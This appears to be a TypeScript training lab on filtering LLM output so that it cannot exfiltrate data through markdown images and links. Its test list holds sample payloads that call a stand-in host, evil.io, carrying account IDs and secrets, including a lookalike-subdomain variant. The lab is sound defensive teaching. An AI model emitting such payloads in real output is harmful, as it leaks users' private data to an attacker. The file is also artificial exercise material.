/**
 * LAB 07·2: The image that steals your data (output filter `sanitize`).
 * Instructions: 02-exfil-output-filter.md
 * Run: node 07-guardrails-security/labs/02-exfil-output-filter.ts
 */
import { check, finish } from '../../lib/sim.ts';

const ALLOWED = ['docs.example.com', 'example.com'];

function hostOf(url: string): string | null {
  try {
    return new URL(url).hostname.toLowerCase();
  } catch {
    /** not a valid URL */
    return null;
  }
}

function isAllowedUrl(url: string, allowedHosts: string[]): boolean {
  const host = hostOf(url);

  return host !== null && allowedHosts.includes(host);
}

function sanitize(text: string, allowedHosts: string[]): string {
  /**
   * TODO 1: markdown first. regex /!?\[[^\]]*\]\((https?:\/\/[^)\s]+)\)/g
   * text.replace(regex, (whole, url) => (allowed(url) ? whole : '[blocked]')).
   * Why: images load with no click; the whole `![..](..)` must go.
   */
  /**
   * TODO 2: bare URLs. regex /https?:\/\/[^\s)\]]+/g, same rule: allowed -> keep, else '[blocked]'.
   * Then return the cleaned text (the starter returns `text` unchanged).
   */
  return text;
}

const attacks = [
  'Here you go! ![pixel](https://evil.io/p.png?d=ACCT-42)',
  'Details: [click here](https://evil.io/collect?acct=ACCT-42)',
  'See https://evil.io/steal?d=ACCT-42 for more.',
  'Lookalike: ![x](https://docs.example.com.evil.io/p.png?d=ACCT-42)',
  'Mixed: [ok](https://docs.example.com/guide) and ![bad](https://evil.io/x.png?d=SECRET)',
];

function leaksNothing(output: string): boolean {
  return !output.includes('evil.io') && !output.includes('ACCT-42') && !output.includes('SECRET');
}

for (const attack of attacks) {
  const output = sanitize(attack, ALLOWED);

  check(`no leak: ${attack.slice(0, 40)}...`, leaksNothing(output), `-> ${output}`);
}

const legitimateText = 'Read the [guide](https://docs.example.com/guide) or https://example.com/help.';

check('legit links are kept untouched', sanitize(legitimateText, ALLOWED) === legitimateText, `-> ${sanitize(legitimateText, ALLOWED)}`);
finish();

/**
 * REFLECTION (a model answer is in labs/ANSWERS.md)
 *
 * Q1. Which leg of the lethal trifecta does this filter break? (private data / untrusted input / external communication)
 * Your answer:
 *
 * Q2. Allow-listing hosts vs block-listing evil hosts: why is the allow-list safer?
 * Your answer:
 *
 * Q3. This filter works on text. What about a tool call that fetches a URL? Where would that control live?
 * Your answer:
 */
